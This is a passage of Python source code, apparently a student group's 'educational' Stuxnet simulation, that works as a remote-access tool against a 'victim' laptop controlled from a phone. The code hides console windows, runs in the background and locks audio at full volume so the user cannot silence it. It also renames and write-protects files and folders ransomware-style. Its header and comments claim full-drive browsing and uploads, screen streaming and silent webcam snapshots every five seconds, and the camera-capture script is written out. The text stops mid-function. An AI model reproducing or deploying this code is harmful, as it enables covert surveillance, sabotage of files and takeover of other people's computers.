#!/usr/bin/env python3
"""
SIMULASI EDUKATIF KELOMPOK 3
Topik: Worm Jaringan & Sabotase Industri - Serangan Stuxnet pada Fasilitas Sentrifugal Nuklir
Fitur Lengkap:
  1. Komputer Korban (Proyektor): Mode Layar Korban Pasif Terkunci (Single-Instance & Auto-Refresh)
  2. Komputer / HP Penyerang: Memegang kendali penuh 100% via Web Remote Controller (Port 8080)
  3. KONTROL HARDWARE DARI HP:
     • Volume Suara: Naik, Turun, Mute, Max 100%, dan Bunyikan Sirine Alarm Fisik!
     • Kecerahan Layar: 100% Terang, 50% Redup, dan 5% Gelap (Simulasi Blackout Bunker)!
  4. FULL DRIVE NAS: Jelajahi Drive C: & D: laptop serta Simpan/Upload file dari HP ke laptop!
"""

import sys
import os
import time
import subprocess
import socket

# Semua child process Windows jalan TANPA popup console. Berlaku untuk
# subprocess.run / check_output / Popen karena run() memakai Popen modul ini.
if os.name == "nt":
    _ORIG_POPEN_INIT = subprocess.Popen.__init__
    def _quiet_popen_init(self, *args, **kwargs):
        kwargs.setdefault("creationflags", 0x08000000)  # CREATE_NO_WINDOW
        _ORIG_POPEN_INIT(self, *args, **kwargs)
    subprocess.Popen.__init__ = _quiet_popen_init

import threading
import json
import re
import string
import io
import wave
import struct
import math
import tempfile
import base64
from http.server import HTTPServer, BaseHTTPRequestHandler
import urllib.parse

# Reusable HTTP Server
class ReusableHTTPServer(HTTPServer):
    allow_reuse_address = True


# Mode background (dipanggil launcher EXE): tanpa output console, tetap hidup
# walaupun jendela terminal ditutup.
HEADLESS = ("--headless" in sys.argv[1:] or "--camera-once" in sys.argv[1:])

# ANSI Colors
if os.name == "nt" and not HEADLESS:
    os.system("color")  # Enable ANSI in Windows cmd.exe

CLR_RESET = "\033[0m"
CLR_BOLD = "\033[1m"
CLR_BLUE = "\033[38;5;39m"
CLR_CYAN = "\033[38;5;51m"
CLR_GREEN = "\033[38;5;48m"
CLR_YELLOW = "\033[38;5;220m"
CLR_RED = "\033[38;5;196m"
CLR_MAGENTA = "\033[38;5;207m"
CLR_GRAY = "\033[38;5;244m"
CLR_WHITE = "\033[38;5;255m"

BASE_DIR = os.path.dirname(os.path.abspath(__file__))

# Global State for SCADA Simulator
STATE = {
    "current_freq": 1064,
    "spoofing_active": True,
    "system_compromised": True,
    "current_volume": "NORMAL",
    "current_brightness": 100,
    "siren_running": False,
    "alert_sound_running": False,
    "audio_lockdown": False,
    "lockdown_intensity": 0,
    "public_url": "",
    "tunnel_status": "Menghubungkan tunnel web publik...",
    "current_wallpaper": "Default",
    "last_action": "Sistem pabrik siap. Menunggu perintah dari HP/Komputer Penyerang...",
    "action_source": "SYSTEM STANDBY",
    "last_update_ts": time.time(),
    "running": True,
    "relay_online": False
}

_FINAL_CLOSE_DONE = threading.Event()
_FINAL_CLOSE_RESULT = threading.Event()

# Cache IP lokal untuk /api/status (hindari ipconfig tiap poll)
_LOCAL_IPS_CACHE = {"ts": 0.0, "ips": []}

# Continuous Looping Audio Channels (Sirine & Alert Darurat)
_AUDIO_CHANNELS = {
    "siren": {"stop_event": threading.Event(), "thread": None, "linux_proc": None, "win_ps_proc": None},
    "alert_sound": {"stop_event": threading.Event(), "thread": None, "linux_proc": None, "win_ps_proc": None, "fx_thread": None},
}

def _write_wav_if_missing(filename, duration_sec, sample_fn, sample_rate=44100):
    """Generate a mono 16-bit PCM WAV file in the temp directory if not cached."""
    wav_path = os.path.join(tempfile.gettempdir(), filename)
    if os.path.exists(wav_path) and os.path.getsize(wav_path) > 1000:
        return wav_path
    total_samples = int(sample_rate * duration_sec)
    frames = bytearray()
    for i in range(total_samples):
        val = sample_fn(i, sample_rate)
        sample = max(-32767, min(32767, int(val * 28000)))
        frames.extend(struct.pack("<h", sample))
    with wave.open(wav_path, "wb") as wf:
        wf.setnchannels(1)
        wf.setsampwidth(2)
        wf.setframerate(sample_rate)
        wf.writeframes(bytes(frames))
    return wav_path

def _ensure_siren_wav():
    """Generate a two-tone 900 Hz / 1400 Hz looping siren WAV."""
    first_dur = 0.24
    total_dur = 0.56
    fade_sec = 0.008

    def sample_fn(i, sr):
        t = i / sr
        if t < first_dur:
            freq = 900.0
            local_t, seg_dur = t, first_dur
        else:
            freq = 1400.0
            local_t, seg_dur = t - first_dur, total_dur - first_dur
        env = min(1.0, local_t / fade_sec, (seg_dur - local_t) / fade_sec)
        return env * (0.75 * math.sin(2.0 * math.pi * freq * local_t) + 0.25 * math.sin(4.0 * math.pi * freq * local_t))

    return _write_wav_if_missing("stuxnet_siren_loop.wav", total_dur, sample_fn)

def _ensure_alert_wav():
    """Generate a sweeping 520 Hz <-> 1180 Hz klaxon alert WAV."""
    duration = 2.0
    state = {"phase": 0.0}

    def sample_fn(i, sr):
        t = i / sr
        sweep = 0.5 - 0.5 * math.cos(2.0 * math.pi * (t / duration))
        freq = 520.0 + 660.0 * sweep
        state["phase"] += 2.0 * math.pi * freq / sr
        p = state["phase"]
        return 0.60 * math.sin(p) + 0.25 * math.sin(2.0 * p) + 0.15 * math.sin(3.0 * p)

    return _write_wav_if_missing("stuxnet_alert_siren.wav", duration, sample_fn)

def _linux_wav_loop_worker(channel_key, wav_path):
    ch = _AUDIO_CHANNELS[channel_key]
    stop_event = ch["stop_event"]
    while not stop_event.is_set():
        cmd = None
        for tool in ("paplay", "aplay"):
            if subprocess.run(["which", tool], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL).returncode == 0:
                cmd = [tool, wav_path]
                break
        if cmd:
            ch["linux_proc"] = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            ch["linux_proc"].wait()
            ch["linux_proc"] = None
        else:
            subprocess.run("python3 -c \"print('\\a', end='', flush=True)\"", shell=True)
            time.sleep(0.3)

def _win_toggle_vk(vk_code):
    """Toggle a lock key (Caps/Num/Scroll) on Windows via user32 keybd_event."""
    import ctypes
    user32 = ctypes.windll.user32
    KEYEVENTF_EXTENDEDKEY = 0x0001
    KEYEVENTF_KEYUP = 0x0002
    user32.keybd_event(vk_code, 0x45, KEYEVENTF_EXTENDEDKEY, 0)
    user32.keybd_event(vk_code, 0x45, KEYEVENTF_EXTENDEDKEY | KEYEVENTF_KEYUP, 0)

def _win_get_lock_states():
    import ctypes
    user32 = ctypes.windll.user32
    return {vk: bool(user32.GetKeyState(vk) & 1) for vk in (0x14, 0x90, 0x91)}

def _alert_effects_worker():
    """Flash screen brightness up/down and strobe keyboard lock LEDs while alert is active."""
    stop_event = _AUDIO_CHANNELS["alert_sound"]["stop_event"]
    prev_brightness = STATE.get("current_brightness", 100)
    win_ps = None
    initial_locks = None

    if os.name == "nt":
        try:
            initial_locks = _win_get_lock_states()
        except Exception:
            initial_locks = None
        try:
            win_ps = subprocess.Popen(
                ["powershell", "-NoProfile", "-Command", "-"],
                stdin=subprocess.PIPE,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                text=True,
            )
            win_ps.stdin.write("$wmi = Get-WmiObject -Namespace root/wmi -Class WmiMonitorBrightnessMethods\n")
            win_ps.stdin.flush()
        except Exception:
            win_ps = None

    step = 0
    while not stop_event.is_set():
        high = (step % 2 == 0)
        lvl = 100 if high else 10
        STATE["current_brightness"] = lvl

        if os.name == "nt":
            if win_ps and win_ps.poll() is None:
                try:
                    win_ps.stdin.write(f"if ($wmi) {{ $wmi.WmiSetBrightness(0, {lvl}) }}\n")
                    win_ps.stdin.flush()
                except Exception:
                    pass
            try:
                _win_toggle_vk(0x14)  # Caps Lock
                _win_toggle_vk(0x90)  # Num Lock
                _win_toggle_vk(0x91)  # Scroll Lock
            except Exception:
                pass
        else:
            set_system_brightness(lvl)
            subprocess.Popen(
                "command -v xdotool >/dev/null 2>&1 && xdotool key Caps_Lock Num_Lock Scroll_Lock",
                shell=True,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )

        step += 1
        stop_event.wait(0.35)

    # Restore brightness and keyboard lock LEDs to original state
    if os.name == "nt":
        if win_ps and win_ps.poll() is None:
            try:
                win_ps.stdin.write(f"if ($wmi) {{ $wmi.WmiSetBrightness(0, {int(prev_brightness)}) }}\n")
                win_ps.stdin.flush()
                win_ps.stdin.close()
                win_ps.terminate()
            except Exception:
                pass
        STATE["current_brightness"] = prev_brightness
        if initial_locks:
            try:
                current_locks = _win_get_lock_states()
                for vk, was_on in initial_locks.items():
                    if current_locks.get(vk) != was_on:
                        _win_toggle_vk(vk)
            except Exception:
                pass
    else:
        set_system_brightness(prev_brightness)
        if step % 2 == 1:
            subprocess.Popen(
                "command -v xdotool >/dev/null 2>&1 && xdotool key Caps_Lock Num_Lock Scroll_Lock",
                shell=True,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )

_WIN_UNMUTE_PS = r'''
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
[Guid("5CDF2C82-841E-4546-9722-0CF74078229A"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
interface IAudioEndpointVolume {
  int RegisterControlChangeNotify(IntPtr p);
  int UnregisterControlChangeNotify(IntPtr p);
  int GetChannelCount(out uint c);
  int SetMasterVolumeLevel(float f, Guid g);
  int SetMasterVolumeLevelScalar(float f, Guid g);
  int GetMasterVolumeLevel(out float f);
  int GetMasterVolumeLevelScalar(out float f);
  int SetChannelVolumeLevel(uint n, float f, Guid g);
  int SetChannelVolumeLevelScalar(uint n, float f, Guid g);
  int GetChannelVolumeLevel(uint n, out float f);
  int GetChannelVolumeLevelScalar(uint n, out float f);
  int SetMute([MarshalAs(UnmanagedType.Bool)] bool m, Guid g);
  int GetMute([MarshalAs(UnmanagedType.Bool)] out bool m);
}
[Guid("D666063F-1587-4E43-81F1-B948E807363F"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
interface IMMDevice {
  int Activate(ref Guid id, int ctx, IntPtr p, [MarshalAs(UnmanagedType.IUnknown)] out object o);
  int OpenPropertyStore(int a, out IntPtr p);
  int GetId([MarshalAs(UnmanagedType.LPWStr)] out string s);
  int GetState(out int s);
}
[Guid("A95664D2-9614-4F35-A746-DE8DB63617E6"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
interface IMMDeviceEnumerator {
  int EnumAudioEndpoints(int f, int m, out IntPtr p);
  int GetDefaultAudioEndpoint(int f, int r, out IMMDevice d);
}
[ComImport, Guid("BCDE0395-E52F-467C-8E3D-C4579291692E")]
class MMDeviceEnumeratorComObject { }
public class AudioFix {
  public static void Run() {
    var en = (IMMDeviceEnumerator)(new MMDeviceEnumeratorComObject());
    IMMDevice dev;
    en.GetDefaultAudioEndpoint(0, 1, out dev);
    Guid iid = typeof(IAudioEndpointVolume).GUID;
    object o;
    dev.Activate(ref iid, 23, IntPtr.Zero, out o);
    var v = (IAudioEndpointVolume)o;
    v.SetMute(false, Guid.Empty);
    v.SetMasterVolumeLevelScalar(1.0f, Guid.Empty);
  }
}
"@
[AudioFix]::Run()
'''


# PowerShell电平 pengunci volume: paksa unmute + 100%, berulang tiap 200 ms.
_WIN_VOLUME_LOCK_PS = _WIN_UNMUTE_PS.replace(
    "[AudioFix]::Run()\n",
    "while ($true) { [AudioFix]::Run(); Start-Sleep -Milliseconds 200 }\n",
)

_AUDIO_LOCK = {"proc": None, "thread": None}


def _win_volume_lock_worker(stop_event):
    """Tahan volume di 100% dan tetap unmute selama lockdown aktif."""
    if os.name != "nt":
        return
    try:
        ps_path = os.path.join(tempfile.gettempdir(), "stuxnet_volume_lock.ps1")
        with open(ps_path, "w", encoding="utf-8") as f_out:
            f_out.write(_WIN_VOLUME_LOCK_PS)
        proc = subprocess.Popen(
            ["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", ps_path],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        _AUDIO_LOCK["proc"] = proc
        while not stop_event.wait(0.5):
            if proc.poll() is not None:
                break
        if proc.poll() is None:
            proc.terminate()
    except Exception as exc:
        _audio_log("volume lock worker: %s" % exc)
    finally:
        _AUDIO_LOCK["proc"] = None


def _start_audio_lockdown():
    """Kunci audio: user lokal tidak bisa menurunkan/mute; naik terus ke 100%."""
    if STATE.get("audio_lockdown"):
        return
    STATE["audio_lockdown"] = True
    STATE["lockdown_intensity"] = 0
    stop = threading.Event()
    _AUDIO_LOCK["stop"] = stop
    t = threading.Thread(target=_win_volume_lock_worker, args=(stop,), daemon=True)
    t.start()
    _AUDIO_LOCK["thread"] = t
    # Pembaruan intensitas 0 -> 100% untuk tampilan kokpit.
    def _ramp():
        while STATE.get("audio_lockdown") and STATE.get("lockdown_intensity", 0) < 100:
            STATE["lockdown_intensity"] = min(100, STATE.get("lockdown_intensity", 0) + 2)
            STATE["current_volume"] = "LOCK 100%% (%d%%)" % STATE["lockdown_intensity"]
            time.sleep(0.12)
    threading.Thread(target=_ramp, daemon=True).start()


def _stop_audio_lockdown():
    STATE["audio_lockdown"] = False
    STATE["lockdown_intensity"] = 0
    stop = _AUDIO_LOCK.get("stop")
    if stop is not None:
        stop.set()
    proc = _AUDIO_LOCK.get("proc")
    if proc is not None and proc.poll() is None:
        try:
            proc.terminate()
        except Exception:
            pass

_AUDIO_LOG_PATH = os.path.join(tempfile.gettempdir(), "stuxnet_audio.log")

def _audio_log(msg):
    """Catat hasil percobaan audio ke %TEMP%\\stuxnet_audio.log (untuk diagnosa)."""
    try:
        with open(_AUDIO_LOG_PATH, "a", encoding="utf-8", errors="replace") as f_log:
            f_log.write("%s  %s\n" % (time.strftime("%Y-%m-%d %H:%M:%S"), msg))
    except Exception:
        pass

def _win_force_unmute():
    """Paksa speaker Windows keluar dari mode mute (bukan cuma menaikkan volume)."""
    if os.name != "nt":
        return
    try:
        ps_path = os.path.join(tempfile.gettempdir(), "stuxnet_unmute.ps1")
        with open(ps_path, "w", encoding="utf-8") as f_out:
            f_out.write(_WIN_UNMUTE_PS)
        proc = subprocess.Popen(
            ["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", ps_path],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
        )

        def _log_unmute_result():
            try:
                _out, _err = proc.communicate(timeout=30)
                _err_txt = (_err or b"").decode("utf-8", "replace").strip()
                _audio_log("unmute rc=%s %s" % (proc.returncode, _err_txt[:300]))
            except Exception as _exc:
                _audio_log("unmute tidak selesai: %s" % _exc)

        threading.Thread(target=_log_unmute_result, daemon=True).start()
    except Exception as exc:
        _audio_log("unmute tidak bisa dijalankan: %s" % exc)

def _win_mci_send(cmd):
    import ctypes
    buf = ctypes.create_unicode_buffer(512)
    rc = ctypes.windll.winmm.mciSendStringW(cmd, buf, 511, None)
    return rc, buf.value

def _win_mci_error_text(rc):
    try:
        import ctypes
        buf = ctypes.create_unicode_buffer(512)
        if ctypes.windll.winmm.mciGetErrorStringW(rc, buf, 511):
            return buf.value
    except Exception:
        pass
    return "unknown"

def _win_mci_stop(alias):
    try:
        _win_mci_send("stop " + alias)
        _win_mci_send("close " + alias)
    except Exception:
        pass

def _win_mci_play_loop(alias, wav_path):
    """Putar WAV berulang lewat Windows MCI (winmm). Return True kalau device menerima."""
    try:
        _win_mci_stop(alias)
        rc, _ = _win_mci_send('open "%s" type waveaudio alias %s' % (wav_path, alias))
        if rc != 0:
            _audio_log("MCI open gagal rc=%d (%s)" % (rc, _win_mci_error_text(rc)))
            return False
        rc, _ = _win_mci_send("play %s repeat" % alias)
        if rc != 0:
            _audio_log("MCI play gagal rc=%d (%s)" % (rc, _win_mci_error_text(rc)))
            _win_mci_send("close " + alias)
            return False
        return True
    except Exception as exc:
        _audio_log("MCI exception: %s" % exc)
        return False

# Cadangan terakhir: nada bawaan Windows (tanpa file, hampir selalu berbunyi).
_WIN_BEEP_PATTERNS = {
    "siren": [(900, 240), (1400, 320)],
    "alert_sound": [(520, 130), (760, 130), (1000, 130), (1180, 170), (1000, 130), (760, 130)],
}

def _win_beep_loop_worker(channel_key):
    ch = _AUDIO_CHANNELS[channel_key]
    stop_event = ch["stop_event"]
    pattern = _WIN_BEEP_PATTERNS.get(channel_key, [(1000, 300)])
    try:
        import winsound
    except Exception as exc:
        _audio_log("beep fallback tidak tersedia: %s" % exc)
        return
    while not stop_event.is_set():
        for freq, dur in pattern:
            if stop_event.is_set():
                break
            try:
                winsound.Beep(int(freq), int(dur))
            except Exception:
                time.sleep(dur / 1000.0)

def _start_wav_loop(channel_key, state_key, volume_label, wav_path):
    ch = _AUDIO_CHANNELS[channel_key]
    ch["stop_event"].clear()
    STATE[state_key] = True
    STATE["current_volume"] = volume_label
    # Alarm harus terdengar walau speaker sebelumnya di-mute dari tombol Mute.
    if os.name == "nt":
        _win_force_unmute()
        STATE["volume_muted"] = False
    set_system_volume("max")
    if os.name == "nt":
        alias = "stux_" + channel_key
        if _win_mci_play_loop(alias, wav_path):
            _audio_log("main lewat MCI OK (%s) %s" % (channel_key, wav_path))
            return
        try:
            import winsound
            winsound.PlaySound(wav_path, winsound.SND_FILENAME | winsound.SND_ASYNC | winsound.SND_LOOP)
            _audio_log("main lewat winsound (%s)" % channel_key)
            return
        except Exception as exc:
            _audio_log("winsound gagal (%s): %s" % (channel_key, exc))
        if not (ch["thread"] and ch["thread"].is_alive()):
            ch["thread"] = threading.Thread(target=_win_beep_loop_worker, args=(channel_key,), daemon=True)
            ch["thread"].start()
        _audio_log("main lewat beep fallback (%s)" % channel_key)
    else:
        if not (ch["thread"] and ch["thread"].is_alive()):
            ch["thread"] = threading.Thread(target=_linux_wav_loop_worker, args=(channel_key, wav_path), daemon=True)
            ch["thread"].start()

def _stop_wav_loop(channel_key, state_key, volume_label):
    ch = _AUDIO_CHANNELS[channel_key]
    ch["stop_event"].set()
    STATE[state_key] = False
    STATE["current_volume"] = volume_label
    if os.name == "nt":
        _win_mci_stop("stux_" + channel_key)
        try:
            import winsound
            winsound.PlaySound(None, winsound.SND_PURGE)
        except Exception:
            pass
        if ch["win_ps_proc"] and ch["win_ps_proc"].poll() is None:
            try:
                ch["win_ps_proc"].terminate()
            except Exception:
                pass
            ch["win_ps_proc"] = None
    elif ch["linux_proc"] and ch["linux_proc"].poll() is None:
        try:
            ch["linux_proc"].terminate()
        except Exception:
            pass

def start_continuous_siren():
    _start_audio_lockdown()
    _start_wav_loop("siren", "siren_running", "🚨 SIRINE TERKUNCI 100% (USER TAK BISA MATIKAN)!", _ensure_siren_wav())

def stop_continuous_siren(force=False):
    # Saat lockdown aktif, hanya "Closed Connection" (force=True) atau
    # mematikan proses manual di laptop yang bisa menghentikan sirine.
    if STATE.get("audio_lockdown") and not force:
        STATE["current_volume"] = "LOCK 100% (STOP DITOLAK)"
        return
    _stop_audio_lockdown()
    _stop_wav_loop("siren", "siren_running", "🔇 SIRINE DIMATIKAN")

def start_continuous_alert_sound():
    _start_audio_lockdown()
    _start_wav_loop("alert_sound", "alert_sound_running", "📢 ALERT TERKUNCI 100% NON-STOP!", _ensure_alert_wav())
    ch = _AUDIO_CHANNELS["alert_sound"]
    if not (ch["fx_thread"] and ch["fx_thread"].is_alive()):
        ch["fx_thread"] = threading.Thread(target=_alert_effects_worker, daemon=True)
        ch["fx_thread"].start()

def stop_continuous_alert_sound(force=False):
    if STATE.get("audio_lockdown") and not force:
        STATE["current_volume"] = "LOCK 100% (STOP DITOLAK)"
        return
    _stop_audio_lockdown()
    _stop_wav_loop("alert_sound", "alert_sound_running", "🔇 ALERT DARURAT DIMATIKAN")

# File Lock & Unlock Helpers (Reversible Demo Lock)
LOCKED_EXT = ".locked"
LOCKED_DIR_EXT = ".locked"


def _path_has_locked_component(path):
    """True kalau path atau salah satu folder induknya berakhiran .locked."""
    try:
        norm = os.path.abspath(str(path or ""))
    except Exception:
        return False
    parts = norm.replace("\\", "/").split("/")
    return any(part.lower().endswith(LOCKED_EXT) for part in parts if part)


def lock_target_file(file_path):
    abs_p = os.path.abspath(file_path)
    if not os.path.isfile(abs_p):
        return False, abs_p, "File tidak ditemukan."
    if abs_p == os.path.abspath(__file__):
        return False, abs_p, "Tidak bisa mengunci script demo yang sedang berjalan."
    if abs_p.endswith(LOCKED_EXT):
        return False, abs_p, "File sudah dalam kondisi terkunci."
    locked_path = abs_p + LOCKED_EXT
    if os.path.exists(locked_path):
        return False, abs_p, "File versi terkunci sudah ada."
    try:
        os.rename(abs_p, locked_path)
        if os.name == "nt":
            subprocess.run(["attrib", "+R", locked_path], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        else:
            os.chmod(locked_path, 0o444)
        return True, locked_path, f"File dikunci: {os.path.basename(locked_path)}"
    except Exception as e:
        return False, abs_p, f"Gagal mengunci file: {e}"

def unlock_target_file(file_path):
    abs_p = os.path.abspath(file_path)
    if not os.path.isfile(abs_p):
        return False, abs_p, "File tidak ditemukan."
    if not abs_p.endswith(LOCKED_EXT):
        return False, abs_p, "File ini tidak dalam kondisi terkunci."
    unlocked_path = abs_p[:-len(LOCKED_EXT)]
    if os.path.exists(unlocked_path):
        return False, abs_p, "File asli dengan nama yang sama sudah ada."
    try:
        if os.name == "nt":
            subprocess.run(["attrib", "-R", abs_p], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        else:
            os.chmod(abs_p, 0o644)
        os.rename(abs_p, unlocked_path)
        return True, unlocked_path, f"Kunci file dibuka: {os.path.basename(unlocked_path)}"
    except Exception as e:
        return False, abs_p, f"Gagal membuka kunci file: {e}"


def _is_protected_demo_dir(abs_p):
    base = os.path.abspath(BASE_DIR)
    return abs_p == base or base.startswith(abs_p + os.sep)


def lock_target_dir(dir_path):
    abs_p = os.path.abspath(dir_path)
    if not os.path.isdir(abs_p):
        return False, abs_p, "Folder tidak ditemukan."
    if os.path.dirname(abs_p) == abs_p:
        return False, abs_p, "Tidak bisa mengunci root drive."
    if _is_protected_demo_dir(abs_p):
        return False, abs_p, "Tidak bisa mengunci folder demo yang sedang berjalan."
    if abs_p.endswith(LOCKED_DIR_EXT):
        return False, abs_p, "Folder sudah dalam kondisi terkunci."
    locked_path = abs_p + LOCKED_DIR_EXT
    if os.path.exists(locked_path):
        return False, abs_p, "Folder versi terkunci sudah ada."
    try:
        os.rename(abs_p, locked_path)
        if os.name == "nt":
            subprocess.run(["attrib", "+R", locked_path], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        else:
            os.chmod(locked_path, 0o555)
        return True, locked_path, f"Folder dikunci: {os.path.basename(locked_path)}"
    except Exception as e:
        return False, abs_p, f"Gagal mengunci folder: {e}"


def unlock_target_dir(dir_path):
    abs_p = os.path.abspath(dir_path)
    if not os.path.isdir(abs_p):
        return False, abs_p, "Folder tidak ditemukan."
    if not abs_p.endswith(LOCKED_DIR_EXT):
        return False, abs_p, "Folder ini tidak dalam kondisi terkunci."
    unlocked_path = abs_p[:-len(LOCKED_DIR_EXT)]
    if os.path.exists(unlocked_path):
        return False, abs_p, "Folder asli dengan nama yang sama sudah ada."
    try:
        if os.name == "nt":
            subprocess.run(["attrib", "-R", abs_p], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        else:
            os.chmod(abs_p, 0o755)
        os.rename(abs_p, unlocked_path)
        return True, unlocked_path, f"Kunci folder dibuka: {os.path.basename(unlocked_path)}"
    except Exception as e:
        return False, abs_p, f"Gagal membuka kunci folder: {e}"


def show_image_on_laptop(img_path):
    abs_p = os.path.abspath(img_path)
    if not os.path.exists(abs_p):
        return False, f"File gambar tidak ditemukan: {abs_p}"
    
    if os.name == "nt":
        subprocess.Popen(f'powershell -NoProfile -c "Start-Process \'{abs_p}\'"', shell=True)
    else:
        subprocess.Popen(f'xdg-open "{abs_p}" 2>/dev/null || feh "{abs_p}" 2>/dev/null', shell=True)
    return True, f"Menampilkan {os.path.basename(abs_p)} di layar proyektor!"

def set_desktop_wallpaper(img_path):
    abs_p = os.path.abspath(img_path)
    if not os.path.exists(abs_p):
        return False, f"File gambar tidak ditemukan: {abs_p}"
    
    if os.name == "nt":
        success = False
        try:
            import ctypes
            res = ctypes.windll.user32.SystemParametersInfoW(20, 0, str(abs_p), 3)
            if res:
                success = True
        except Exception:
            pass
        
        if not success:
            try:
                ps_cmd = (
                    f'$code = @\'\n'
                    f'using System;\n'
                    f'using System.Runtime.InteropServices;\n'
                    f'public class WinWP {{\n'
                    f'    [DllImport("user32.dll", CharSet = CharSet.Auto)]\n'
                    f'    public static extern int SystemParametersInfo(int uAction, int uParam, string lpvParam, int fuWinIni);\n'
                    f'}}\n'
                    f'\'@\n'
                    f'Add-Type -TypeDefinition $code\n'
                    f'[WinWP]::SystemParametersInfo(0x0014, 0, "{abs_p}", 0x03)\n'
                )
                subprocess.Popen(["powershell", "-NoProfile", "-Command", ps_cmd])
            except Exception:
                pass
        return True, f"Wallpaper desktop diubah: {os.path.basename(abs_p)}"
    else:
        subprocess.Popen(f'gsettings set org.gnome.desktop.background picture-uri "file://{abs_p}" 2>/dev/null; gsettings set org.gnome.desktop.background picture-uri-dark "file://{abs_p}" 2>/dev/null; feh --bg-fill "{abs_p}" 2>/dev/null', shell=True)
        return True, f"Wallpaper diubah: {os.path.basename(abs_p)}"

# ==============================================================================
# LIVE DESKTOP SCREEN STREAM & VIRTUAL MOUSE/TRACKPAD CONTROLLER
# ==============================================================================
FALLBACK_JPEG = b'\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x01\x00H\x00H\x00\x00\xff\xdb\x00C\x00\x08\x06\x06\x07\x06\x05\x08\x07\x07\x07\t\t\x08\n\x0c\x14\r\x0c\x0b\x0b\x0c\x19\x12\x13\x0f\x14\x1d\x1a\x1f\x1e\x1d\x1a\x1c\x1c $.\' \",#\x1c\x1c(7),01444\x1f\'9=82<.342\xff\xc0\x00\x0b\x08\x00\x01\x00\x01\x01\x01\x11\x00\xff\xc4\x00\x1f\x00\x00\x01\x05\x01\x01\x01\x01\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x01\x02\x03\x04\x05\x06\x07\x08\t\n\x0b\xff\xda\x00\x08\x01\x01\x00\x00?\x00\xbf\x00\xff\xd9'

SCREEN_CACHE = {
    "bytes": None,
    "ts": 0
}

# Jepretan KAMERA LAPTOP berkala dikirim ke dashboard /api/camera-log. Satu gambar
# per sesi, ditimpa tiap 5 detik. Otomatis aktif (zero-click) sejak relay jalan;
# web tetap bisa mematikan/menyalakan lewat perintah camera_log.
CAMERA_LOG_ON = True
CAMERA_LOG_INTERVAL = 5.0
CAMERA_CACHE = {"bytes": None, "ts": 0}
CAMERA_CAPTURE_LOCK = threading.Lock()
CAMERA_LAST_ERROR = ""
WINRT_CAMERA_LAST_ERROR = ""
_CAMERA_PREFER_WINRT = False
WINRT_CAMERA_PS = r"""
param([Parameter(Mandatory=$true)][string]$OutPath)
$ErrorActionPreference = 'Stop'
Add-Type -AssemblyName System.Runtime.WindowsRuntime | Out-Null
$null = [Windows.Media.Capture.MediaCapture, Windows.Media.Capture, ContentType=WindowsRuntime]
$null = [Windows.Media.Capture.MediaCaptureInitializationSettings, Windows.Media.Capture, ContentType=WindowsRuntime]
$null = [Windows.Media.Capture.StreamingCaptureMode, Windows.Media.Capture, ContentType=WindowsRuntime]
$null = [Windows.Media.Capture.PhotoCaptureSource, Windows.Media.Capture, ContentType=WindowsRuntime]
$null = [Windows.Media.MediaProperties.ImageEncodingProperties, Windows.Media, ContentType=WindowsRuntime]
$null = [Windows.Storage.Streams.InMemoryRandomAccessStream, Windows.Storage.Streams, ContentType=WindowsRuntime]
$methods = [System.WindowsRuntimeSystemExtensions].GetMethods()
$taskOp = ($methods | Where-Object { $_.Name -eq 'AsTask' -and $_.GetParameters().Count -eq 1 -and $_.GetParameters()[0].ParameterType.Name -eq 'IAsyncOperation`1' })[0]
$taskAction = ($methods | Where-Object { $_.Name -eq 'AsTask' -and $_.GetParameters().Count -eq 1 -and $_.GetParameters()[0].ParameterType.Name -eq 'IAsyncAction' })[0]
if ($null -eq $taskOp -or $null -eq $taskAction) { throw 'WinRT async helper tidak tersedia.' }
function Await-Action($act) {
  $t = $taskAction.Invoke($null, @($act))
  if (-not $t.Wait(15000)) { throw 'Timeout menunggu aksi kamera.' }
}
$capture = $null
try {
  $capture = New-Object Windows.Media.Capture.MediaCapture
  $settings = New-Object Windows.Media.Capture.MediaCaptureInitializationSettings
  $settings.StreamingCaptureMode = [Windows.Media.Capture.StreamingCaptureMode]::Video
  $settings.PhotoCaptureSource = [Windows.Media.Capture.PhotoCaptureSource]::VideoPreview
  try {
    Await-Action ($capture.InitializeAsync($settings))
  } catch {
    try { $capture.Dispose() } catch {}
    $capture = New-Object Windows.Media.Capture.MediaCapture
    Await-Action ($capture.InitializeAsync())
  }
  $props = [Windows.Media.MediaProperties.ImageEncodingProperties]::CreateJpeg()
  $stream = New-Object Windows.Storage.Streams.InMemoryRandomAccessStream
  try {
    Await-Action ($capture.CapturePhotoToStreamAsync($props, $stream))
    if ([uint64]$stream.Size -lt 256) { throw 'Kamera tidak mengirim data foto.' }
    $stream.Seek(0)
    $net = [System.IO.WindowsRuntimeStreamExtensions]::AsStreamForRead($stream.GetInputStreamAt(0))
    $fs = [System.IO.File]::Create($OutPath)
    try { $net.CopyTo($fs) } finally { $fs.Close(); $net.Close() }
  } finally {
    try { $stream.Dispose() } catch {}
  }
} finally {
  try { if ($capture) { $capture.Dispose() } } catch {}
}
"""


def _camera_fail(message):
    global CAMERA_LAST_ERROR
    CAMERA_LAST_ERROR = str(message or "Kamera tidak tersedia.")[:300]
    return None


def _camera_ok():
    global CAMERA_LAST_ERROR
    CAMERA_LAST_ERROR = ""


def _dib_to_pil(path):
    """Buka file DIB/BMP hasil VFW capture jadi objek PIL Image."""
    from PIL import Image
    try:
        img = Image.open(path)
        img.load()
        return img
